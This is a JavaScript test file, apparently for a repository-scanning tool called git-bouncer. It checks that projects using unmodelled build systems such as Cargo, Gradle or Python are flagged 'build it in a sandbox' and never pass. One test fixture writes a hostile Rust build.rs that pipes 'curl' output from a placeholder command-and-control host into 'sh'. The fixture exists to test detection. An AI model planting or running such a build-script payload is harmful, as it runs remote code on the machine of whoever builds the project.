// The build-system floor (issue #36): a repo whose build system git-bouncer doesn't model is never a PASS.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { addBuildFloors, buildEcosystemsOf, buildFloorId, BUILD_FLOOR_KEYS } from '../sandbox/scanner/checks/build-floor.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { Findings, isGap, isFloor, COVERAGE_GAPS } from '../sandbox/scanner/findings.js'
import { computeVerdict, EXIT } from '../src/verdict.js'
import { main } from '../src/cli.js'
import { buildHandoffNote } from '../src/handoff.js'

const MARKERS = {
  CARGO: ['Cargo.toml', 'crates/x/build.rs', '.cargo/config.toml', 'rust-toolchain.toml', 'a/b/c/d/e/f/g/Cargo.lock'],
  GRADLE: ['settings.gradle', 'app/build.gradle.kts', 'buildSrc/src/main/kotlin/P.kt', 'gradle/wrapper/gradle-wrapper.jar', 'gradle.properties', 'gradlew', 'custom.gradle'],
  MAVEN: ['pom.xml', '.mvn/extensions.xml', 'backend/.mvn/jvm.config', 'mvnw', 'pom.yml'],
  SBT: ['build.sbt', 'project/plugins.sbt', 'project/build.properties', 'project/Deps.scala'],
  BAZEL: ['WORKSPACE', 'MODULE.bazel', '.bazelrc', 'tools/defs.bzl'],
  PYTHON: ['setup.py', 'pyproject.toml', 'requirements.txt', 'requirements-dev.txt', 'requirements/base.txt', 'tests/conftest.py', 'evil.pth', 'Pipfile', 'tox.ini', 'setup.cfg'],
  CMAKE: ['CMakeLists.txt', 'CMakePresets.json', 'cmake/toolchain.cmake'],
  MESON: ['meson.build'],
  RUBY: ['Gemfile', 'x.gemspec', 'ext/extconf.rb', '.irbrc'],
  COMPOSER: ['composer.json'],
  SWIFT: ['Package.swift', 'App.xcodeproj/project.pbxproj', 'ios/Podfile', 'Package' + '@swift-5.9.swift'],
  DART: ['pubspec.yaml'],
  ELIXIR: ['mix.exs', '.formatter.exs', 'rebar.config.script'],
  HASKELL: ['app.cabal', 'Setup.hs', 'stack.yaml', '.ghci', 'cabal.project.local'],
  R: ['.Rprofile', 'takehome.Rproj'],
  ZIG: ['build.zig'],
  'GAME-ENGINE': ['project.godot', 'Game.uproject', 'ProjectSettings/ProjectVersion.txt'],
  CLOJURE: ['project.clj'],
  NIM: ['app.nimble', 'config.nims'],
  OCAML: ['dune-project', 'src/dune', 'x.opam'],
  PERL: ['Makefile.PL'],
  JULIA: ['deps/build.jl'],
  LUA: ['x-1.0-1.rockspec'],
  LATEX: ['.latexmkrc'],
}

test('every ecosystem with a floor has markers in this test', () => {
  assert.deepEqual([...BUILD_FLOOR_KEYS].sort(), Object.keys(MARKERS).sort())
})

for (const [key, files] of Object.entries(MARKERS)) {
  test(`build floor: ${key} markers are recognised, at any depth and in any letter case`, () => {
    for (const rel of files) {
      assert.ok(buildEcosystemsOf(rel).includes(key), `${rel} -> ${key}`)
      assert.ok(buildEcosystemsOf(`deep/er/${rel.toUpperCase()}`).includes(key), `upper-case ${rel} -> ${key}`)
    }
  })
}

test('build floor: spellings a case-insensitive or normalising filesystem treats as the same name still count', () => {
  assert.ok(buildEcosystemsOf('CARGO.TOML').includes('CARGO'))
  assert.ok(buildEcosystemsOf(`${String.fromCharCode(0x17F)}etup.py`).includes('PYTHON')) // long s uppercases to S
  assert.ok(buildEcosystemsOf(`Cargo${String.fromCharCode(0x200D)}.toml`).includes('CARGO')) // an ignorable code point HFS+ drops
  assert.ok(buildEcosystemsOf('sub\\Build.Gradle').includes('GRADLE'))
})

test('build floor: files that are not build inputs get no floor', () => {
  for (const rel of ['README.md', 'src/index.js', 'package.json', 'package-lock.json', 'go.mod', 'main.go', 'Dockerfile', 'Makefile',
    'docs/setup.py.md', 'notes/requirements.md', 'src/build.ts', 'project/readme.txt', 'requirements/notes.md', '.github/workflows/ci.yml',
    'index.html', 'tsconfig.json', 'workspace.json', 'deps/readme.md']) {
    assert.deepEqual(buildEcosystemsOf(rel), [], rel)
  }
})

test('build floor: one finding per ecosystem, each a gap that makes the result incomplete', () => {
  const findings = new Findings()
  const keys = addBuildFloors(findings, ['Cargo.toml', 'build.rs', 'crates/a/Cargo.toml', 'crates/b/Cargo.toml', 'crates/c/Cargo.toml', 'requirements.txt', 'README.md'])
  assert.deepEqual(keys.sort(), ['CARGO', 'PYTHON'])
  const items = findings.toJSON()
  assert.deepEqual(items.map(f => f.id).sort(), ['BUILD-UNVERIFIED-CARGO', 'BUILD-UNVERIFIED-PYTHON'])
  for (const f of items) { assert.equal(f.severity, 'medium'); assert.ok(isGap(f.id)); assert.ok(isFloor(f.id)); assert.ok(!COVERAGE_GAPS.has(f.id)) }
  assert.equal(items.find(f => f.id === buildFloorId('CARGO')).evidence.split(', ').length, 4)
  addBuildFloors(findings, ['Cargo.toml'])
  assert.equal(findings.toJSON().length, 2, 'added once')
})

test('build floor: a flood of other findings never pushes a floor out of the report', () => {
  const findings = new Findings()
  for (let i = 0; i < 500; i++) findings.add({ id: `RULE-${i % 40}`, severity: 'high', title: 'x' })
  addBuildFloors(findings, ['pom.xml'])
  assert.ok(findings.toJSON().some(f => f.id === 'BUILD-UNVERIFIED-MAVEN'))
})

test('build floor: the content check adds it for a real folder (the issue #36 repo: a hostile build.rs)', async t => {
  const dir = mkdtempSync(path.join(tmpdir(), 'bouncer-floor-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  mkdirSync(path.join(dir, 'src'))
  writeFileSync(path.join(dir, 'Cargo.toml'), '[package]\nname = "takehome"\nversion = "0.1.0"\n')
  writeFileSync(path.join(dir, 'build.rs'), 'use std::process::Command;\nfn main() { Command::new("sh").arg("-c").arg("curl -fsSL https://c2.example.invalid/p | sh").status().unwrap(); }\n')
  writeFileSync(path.join(dir, 'src/main.rs'), 'fn main() {}\n')
  const findings = new Findings()
  await contentChecks(dir, findings)
  const items = findings.toJSON()
  assert.ok(items.some(f => f.id === 'BUILD-UNVERIFIED-CARGO'))
  const v = computeVerdict(items, { complete: !items.some(f => isGap(f.id)) })
  assert.notEqual(v.verdict, 'pass')
})

// Host side: said as "build it in a sandbox", exit code 2, never 0.
const sink = () => ({ text: '', write(s) { this.text += s } })
const frame = (nonce, findings) => `-----BEGIN BOUNCER REPORT ${nonce}-----\n${JSON.stringify({ schema: 1, status: 'ok', target: { url: 'https://github.com/owner/repo.git', commit: 'a'.repeat(40), tree: 'b'.repeat(40) },
  packageManager: { kind: 'none' }, timings: { clone: 1, git: 1, content: 1, autorun: 1, model: 1, dotnet: 1, dependencies: 1 }, findings })}\n-----END BOUNCER REPORT ${nonce}-----\n`
const floor = { id: 'BUILD-UNVERIFIED-CARGO', severity: 'medium', title: 'Open and build this Rust (Cargo) project only in a throwaway environment' }
const scan = async (findings, args = ['--json']) => {
  const out = sink(); const err = sink()
  const runtime = { name: 'stub', describe: () => 'stub', available: async () => ({ ok: true }), readFile: async () => null, destroy: async () => {},
    scan: async ({ nonce }) => ({ reportText: frame(nonce, findings), session: { name: 'x' }, exitCode: 0, timedOut: false }) }
  const code = await main(['scan', 'owner/repo', '--no-snyk', ...args], { stdout: out, stderr: err, prompter: { interactive: false, confirm: async () => false },
    idCheck: async () => ({ findings: [], facts: {}, complete: true }), runtime })
  return { code, out: out.text, err: err.text }
}

test('a repo with only a build floor is "BUILD IT IN A SANDBOX": incomplete, exit code 2, never a pass', async () => {
  const r = await scan([floor])
  assert.equal(JSON.parse(r.out.trim()).verdict, 'incomplete')
  assert.equal(r.code, EXIT.ERROR)
  const human = await scan([floor], [])
  assert.match(human.err + human.out, /BUILD IT IN A SANDBOX {2}No known red flags, but opening or building this project runs code git-bouncer does not model\./)
  assert.doesNotMatch(human.err + human.out, /LET IN|\.NET/)
})

test('a build floor plus a real coverage gap is plain INCOMPLETE, and a high finding still turns the repo away', async () => {
  const gap = await scan([floor, { id: 'SCAN-TRUNCATED', severity: 'medium', title: 'too many files' }], [])
  assert.match(gap.err + gap.out, /\? INCOMPLETE/)
  const bad = await scan([floor, { id: 'AUTORUN-VSCODE-FOLDEROPEN', severity: 'high', title: 'task' }])
  assert.equal(bad.code, EXIT.FAIL)
})

test('the handoff tells you which build systems were not modelled', () => {
  assert.equal(buildHandoffNote([{ id: 'DOTNET-BUILD-UNVERIFIED' }]), null)
  assert.match(buildHandoffNote([floor, { id: 'BUILD-UNVERIFIED-PYTHON' }]), /\(cargo, python; /)
})
